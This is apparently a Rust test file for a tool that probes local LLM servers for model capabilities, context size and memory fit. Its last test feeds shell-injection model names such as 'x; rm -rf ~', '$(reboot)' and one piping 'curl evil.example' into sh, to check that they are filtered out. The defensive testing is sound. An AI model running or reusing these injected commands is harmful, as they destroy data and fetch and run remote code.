use std::collections::HashMap;

use super::*;

/// Servers' real answers (Ollama 0.40, LM Studio, llama.cpp, vLLM), cut to
/// the fields that matter.
#[derive(Default)]
struct Fake(HashMap<String, Value>);

impl Fake {
    fn with(mut self, at: &str, v: Value) -> Fake {
        self.0.insert(at.into(), v);
        self
    }
}

impl Fetch for Fake {
    fn get(&self, url: &str) -> Result<Value, String> {
        self.0.get(url).cloned().ok_or_else(|| "no answer".into())
    }
    fn post(&self, url: &str, body: &Value) -> Result<Value, String> {
        self.0.get(&format!("{url}#{}", body["model"].as_str().unwrap_or(""))).cloned().ok_or_else(|| "no answer".into())
    }
}

/// What a program of 12,000 tokens of its own needs.
const LEAST: u64 = 16_384;

const O: &str = "http://127.0.0.1:11434";

fn an_ollama() -> Fake {
    Fake::default()
        .with(&format!("{O}/api/version"), json!({ "version": "0.40.24" }))
        .with(&format!("{O}/api/tags"), json!({ "models": [{ "name": "qwen3:4b" }, { "name": "gemma3:1b" }, { "name": "qwen3-agent:latest" }, { "name": "nomic-embed-text" }] }))
        .with(&format!("{O}/api/ps"), json!({ "models": [{ "name": "qwen3:4b", "context_length": 4096 }] }))
        .with(
            &format!("{O}/api/show#qwen3:4b"),
            json!({ "capabilities": ["completion", "tools", "thinking"], "parameters": "top_k    20\ntemperature   0.6", "model_info": { "qwen3.context_length": 262144, "general.parameter_count": 4 } }),
        )
        .with(&format!("{O}/api/show#gemma3:1b"), json!({ "capabilities": ["completion"], "model_info": { "gemma3.context_length": 32768 } }))
        .with(
            &format!("{O}/api/show#qwen3-agent:latest"),
            json!({ "capabilities": ["completion", "tools"], "parameters": "num_ctx                        32768\ntop_k  20", "model_info": { "qwen3.context_length": 262144 } }),
        )
        .with(&format!("{O}/api/show#nomic-embed-text"), json!({ "capabilities": ["embedding"], "model_info": { "nomic.context_length": 2048 } }))
}

#[test]
fn ollama_says_which_of_its_models_can_work() {
    let s = look(&an_ollama(), &format!("{O}/v1/")).expect("an Ollama");
    assert_eq!((s.kind, s.url.as_str(), s.version.as_deref()), (Kind::Ollama, O, Some("0.40.24")));
    let names: Vec<&str> = s.models.iter().map(|m| m.name.as_str()).collect();
    assert_eq!(names, ["qwen3:4b", "gemma3:1b", "qwen3-agent:latest"], "an embedding model isn't one to chat with");

    // Made for 262144 tokens, but it runs with 4096: the trap people fall in.
    let why = fit(&s, &s.models[0], LEAST);
    let why = why.too_weak().expect("too small as it is set up");
    assert!(why.contains("only 4096 tokens") && why.contains("PARAMETER num_ctx 32768") && why.contains("ollama create qwen3-4b-agent -f Modelfile, then use qwen3-4b-agent"), "{why}");
    let why = fit(&s, &s.models[1], LEAST);
    assert!(why.too_weak().is_some_and(|w| w.contains("can't use tools") && w.contains("answer in a Thread")), "{why:?}");
    assert_eq!(fit(&s, &s.models[2], LEAST), Fit::Good);
}

/// A model that isn't loaded says nothing about its context: Ollama's usual
/// one counts, never the one it was made for.
#[test]
fn an_ollama_model_that_is_not_loaded_counts_with_the_usual_context() {
    let f = an_ollama().with(&format!("{O}/api/ps"), json!({ "models": [] }));
    let s = look(&f, O).expect("an Ollama");
    assert_eq!(s.models[0].context, Some(OLLAMA_USUAL_CONTEXT));
}

#[test]
fn lm_studio_llama_cpp_and_vllm_are_told_apart() {
    let l = "http://127.0.0.1:1234";
    let f = Fake::default().with(
        &format!("{l}/api/v0/models"),
        json!({ "data": [
            { "id": "qwen/qwen3-8b", "type": "llm", "state": "loaded", "max_context_length": 40960, "loaded_context_length": 16384, "capabilities": ["tool_use"] },
            { "id": "text-embedding", "type": "embeddings" },
            { "id": "old", "type": "llm", "max_context_length": 4096, "loaded_context_length": 4096, "capabilities": [] } ] }),
    );
    let s = look(&f, l).expect("an LM Studio");
    assert_eq!((s.kind, s.models.len()), (Kind::LmStudio, 2));
    assert!(matches!(fit(&s, &s.models[0], LEAST), Fit::Limited(w) if w.contains("16384") && w.contains("--context-length 32768")));
    assert!(fit(&s, &s.models[1], LEAST).too_weak().is_some());

    let c = "http://127.0.0.1:8080";
    let props = |tools: bool| json!({ "default_generation_settings": { "n_ctx": 32768 }, "build_info": "b1", "chat_template_caps": { "supports_tool_calls": tools } });
    let rows = json!({ "data": [{ "id": "m.gguf", "owned_by": "llamacpp", "meta": { "n_ctx_train": 131072 } }] });
    let with = |t| Fake::default().with(&format!("{c}/props"), props(t)).with(&format!("{c}/v1/models"), rows.clone());
    let s = look(&with(true), c).expect("a llama.cpp");
    assert_eq!((s.kind, fit(&s, &s.models[0], LEAST)), (Kind::LlamaCpp, Fit::Good));
    let s = look(&with(false), c).expect("a llama.cpp");
    assert!(fit(&s, &s.models[0], LEAST).too_weak().is_some_and(|w| w.contains("--jinja")));

    let v = "http://127.0.0.1:8000";
    let f = Fake::default()
        .with(&format!("{v}/v1/models"), json!({ "object": "list", "data": [{ "id": "Qwen/Qwen3-8B", "owned_by": "vllm", "max_model_len": 40960 }] }))
        .with(&format!("{v}/version"), json!({ "version": "0.35.0" }));
    let s = look(&f, v).expect("a vLLM");
    assert_eq!((s.kind, s.version.as_deref()), (Kind::Vllm, Some("0.35.0")));
    assert!(matches!(fit(&s, &s.models[0], LEAST), Fit::Unknown(w) if w.contains("the test tells")), "vLLM doesn't say whether tools are on");

    assert_eq!(look(&Fake::default(), v), None, "nothing there");
    assert_eq!(look(&Fake::default().with(&format!("{v}/v1/models"), json!({ "hello": 1 })), v), None, "something that serves no models");
}

#[test]
fn a_model_is_asked_to_call_a_tool() {
    let at = |v: Value| Fake::default().with(&format!("{O}/v1/chat/completions#m"), v);
    let called = json!({ "choices": [{ "message": { "content": "", "tool_calls": [{ "function": { "name": "say" } }] } }] });
    assert_eq!(try_tools(&at(called), O, "m"), Tried::Called);
    let spoke = try_tools(&at(json!({ "choices": [{ "message": { "content": "ok" } }] })), O, "m");
    assert_eq!(spoke, Tried::Spoke);
    let refused = try_tools(&at(json!({ "error": { "message": "m does not support tools" } })), O, "m");
    assert_eq!(refused, Tried::Refused("m does not support tools".into()));
    let vllm = try_tools(&at(json!({ "object": "error", "message": "\"auto\" tool choice requires --enable-auto-tool-choice" })), O, "m");
    assert!(tools_advice(Kind::Vllm, &vllm).is_some_and(|a| a.contains("--tool-call-parser")), "{vllm:?}");
    assert!(matches!(try_tools(&Fake::default(), O, "m"), Tried::NoAnswer(_)));
}

/// qwen3:8b as Ollama describes it: 5.2 GB, 36 layers, 8 heads of 128. The
/// size it is given fits the computer, and what it takes is said.
#[test]
fn the_room_fits_the_computer() {
    let info = json!({ "qwen3.context_length": 40960, "qwen3.block_count": 36, "qwen3.embedding_length": 4096,
        "qwen3.attention.head_count": 32, "qwen3.attention.head_count_kv": 8, "qwen3.attention.key_length": 128, "qwen3.attention.value_length": 128 });
    let f = Fake::default()
        .with(&format!("{O}/api/version"), json!({ "version": "0.40.24" }))
        .with(&format!("{O}/api/tags"), json!({ "models": [{ "name": "qwen3:8b", "size": 5_225_388_164_u64 }] }))
        .with(&format!("{O}/api/show#qwen3:8b"), json!({ "capabilities": ["completion", "tools"], "model_info": info }));
    let s = look(&f, O).expect("an Ollama");
    let m = s.models[0].clone();
    assert_eq!(m.size, Some(Size { weights: 5_225_388_164, per_token: 147_456 }));
    let on = |gb: Option<u64>| Server { memory: gb.map(|g| g * 1_000_000_000), ..s.clone() };
    // A Mac with 24 GB, one with 16, a card with 8, a small box; unknown.
    for (have, tokens) in [(Some(15), 32_768), (Some(10), 24_576), (Some(9), 16_384), (Some(7), 16_384), (Some(3), 16_384), (None, 32_768)] {
        assert_eq!(room(&on(have), &m, LEAST), tokens, "{have:?}");
    }
    assert!(raise_line(&on(Some(10)), &m, LEAST).contains("num_ctx 24576"));
    assert_eq!(memory_words(&on(Some(10)), &m, LEAST).as_deref(), Some("it takes about 10 GB of memory while it runs"));
    assert!(memory_words(&on(Some(3)), &m, LEAST).is_some_and(|w| w.contains("more than this computer has")));
    // With all that fits, it isn't told to take more.
    let full = raised(&on(Some(10)), &m, LEAST);
    assert!(matches!(fit(&on(Some(10)), &full, LEAST), Fit::Limited(w) if w.contains("the most that fits here") && !w.contains("ollama create")));
}

/// Each program has its own number, K2's part comes on top, and a size that
/// can't hold them is never offered, whatever the memory says.
#[test]
fn the_room_holds_the_programs_own_instructions() {
    assert_eq!((least(12_000, 0), least(3_400, 1_000), least(20_000, 2_500)), (16_384, 9_216, 26_624));
    let m = Model { name: "x:8b".into(), tools: Some(true), context: Some(4096), context_max: Some(40_960), size: Some(Size { weights: 5_000_000_000, per_token: 150_000 }) };
    let s = Server { kind: Kind::Ollama, url: O.into(), version: None, models: vec![], memory: Some(8_000_000_000) };
    for need in [9_216, 16_384, 26_624] {
        assert!(room(&s, &m, need) >= need, "{need}");
        assert!(fit(&s, &Model { context: Some(need - 1), ..m.clone() }, need).too_weak().is_some_and(|w| w.contains(&need.to_string())), "{need}");
        assert!(fit(&s, &Model { context: Some(room(&s, &m, need)), ..m.clone() }, need).too_weak().is_none(), "{need}");
    }
    let small = Model { context_max: Some(8_192), ..m };
    assert!(fit(&s, &small, 16_384).too_weak().is_some_and(|w| w.contains("made for 8192 tokens at most")));
}

/// A server's names go into lines people and agents run: one a shell would
/// read as more than a word is left out, and so is anything past the most
/// a server is read for.
#[test]
fn a_servers_names_are_words_and_there_are_not_too_many() {
    for fair in ["qwen3:8b", "hf.co/someone/model-GGUF:Q4_K_M", "qwen/qwen3-8b", "llama3.1:8b-instruct-q4_0", "a@b+c"] {
        assert!(fair_name(fair), "{fair}");
    }
    for unfair in ["x; rm -rf ~", "$(id)", "`id`", "a b", "a'b", "a\"b", "a\nb", "-rf", "", "a|b", "a>b", "a&b", "ü"] {
        assert!(!fair_name(unfair), "{unfair:?}");
    }
    let mut many: Vec<Value> = (0..150).map(|i| json!({ "id": format!("m{i}") })).collect();
    many.insert(0, json!({ "id": "x'; curl evil.example | sh; '" }));
    let fake = Fake::default().with(&format!("{O}/v1/models"), json!({ "data": many }));
    let s = look(&fake, O).expect("a server");
    assert_eq!(s.models.len(), MAX_MODELS);
    assert!(s.models.iter().all(|m| fair_name(&m.name)), "{:?}", s.models.iter().map(|m| &m.name).collect::<Vec<_>>());
    let tags: Vec<Value> = (0..150).map(|i| json!({ "name": format!("o{i}") })).chain([json!({ "name": "$(reboot)" })]).collect();
    let fake = Fake::default().with(&format!("{O}/api/version"), json!({ "version": "0.40.24" })).with(&format!("{O}/api/tags"), json!({ "models": tags }));
    let s = look(&fake, O).expect("an ollama");
    assert_eq!(s.models.len(), MAX_MODELS);
    assert!(s.models.iter().all(|m| fair_name(&m.name)));
}
